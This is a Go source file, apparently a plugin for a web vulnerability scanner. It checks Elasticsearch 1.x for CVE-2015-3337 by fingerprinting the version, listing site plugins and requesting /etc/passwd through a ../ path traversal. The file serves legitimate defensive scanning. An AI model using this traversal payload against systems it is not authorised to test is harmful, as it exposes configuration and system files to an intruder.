package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(ElasticsearchPlugin{}) }

const ruleESPlugin = "app.elasticsearch.cve-2015-3337"

// ElasticsearchPlugin checks Elasticsearch for CVE-2015-3337 (before 1.4.5,
// and 1.5.0 to 1.5.1): a site plugin's files are served from a path that
// ../ climbs out of, without credentials, so any file the node can read is
// served (its configuration, its data).
//
// On Elasticsearch (its root, which names the version; where that doesn't
// rule it out), it lists the site plugins (/_nodes/plugins; head when the
// list is refused) and asks for /etc/passwd through ../ from each (a few):
// a passwd line is the finding. Reads only. Validated on 1.4.4 and 1.6.0
// with the head plugin in test/labs/elasticsearch-plugin.
type ElasticsearchPlugin struct{}

func (ElasticsearchPlugin) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.elasticsearch-plugin",
		Name: "Elasticsearch site plugin path traversal (CVE-2015-3337)",
		Description: "On Elasticsearch 1.x, asks each site plugin for /etc/passwd through ../: the file means a site " +
			"plugin serves any file the node can read. Reads only.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "elasticsearch", "java", "traversal", "disclosure"},
		Rules:         []string{ruleESPlugin},
	}
}

func esPluginAffected(v string) bool {
	pv, ok := versions.ParseVersion(v)
	if !ok {
		return true
	}
	cmp := func(s string) int {
		x, _ := versions.ParseVersion(s)
		return versions.Compare(pv, x)
	}
	return cmp("1.4.5") < 0 || (cmp("1.5.0") >= 0 && cmp("1.5.1") <= 0)
}

func (ElasticsearchPlugin) Run(ctx context.Context, env *engine.Env) error {
	root, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || !bytes.Contains(root.Body, []byte("You Know, for Search")) {
		return nil
	}
	var info struct {
		Version struct {
			Number string `json:"number"`
		} `json:"version"`
	}
	_ = json.Unmarshal(root.Body, &info)
	if info.Version.Number != "" && !esPluginAffected(info.Version.Number) {
		env.Note("Elasticsearch " + info.Version.Number + " is outside CVE-2015-3337's range: not tried")
		return nil
	}
	var plugins []string
	if ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/_nodes/plugins"}).String()); err == nil {
		var nodes struct {
			Nodes map[string]struct {
				Plugins []struct {
					Name string `json:"name"`
					Site bool   `json:"site"`
				} `json:"plugins"`
			} `json:"nodes"`
		}
		if json.Unmarshal(ex.Body, &nodes) == nil {
			seen := map[string]bool{}
			for _, n := range nodes.Nodes {
				for _, p := range n.Plugins {
					if p.Site && !seen[p.Name] && len(plugins) < 3 {
						seen[p.Name] = true
						plugins = append(plugins, p.Name)
					}
				}
			}
		}
	}
	if len(plugins) == 0 {
		plugins = []string{"head"}
	}
	for _, name := range plugins {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		p := "/_plugin/" + url.PathEscape(name) + "/" + strings.Repeat("../", 9) + "etc/passwd"
		req, err := rawRequest(ctx, env, http.MethodGet, p, "")
		if err != nil {
			return nil
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		m := passwdLine.Find(ex.Body)
		if m == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = p
		ev.Highlight = string(m)
		ev.Data = map[string]string{"plugin": name, "version": info.Version.Number,
			"shown": "/etc/passwd was served through ../ from the site plugin " + name}
		env.Emit(finding.Finding{RuleID: ruleESPlugin, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: "/_plugin/" + name + "/"}).String(),
				Method: http.MethodGet, Parameter: "path", ParameterIn: "path"},
			Evidence: ev})
		return nil
	}
	return nil
}
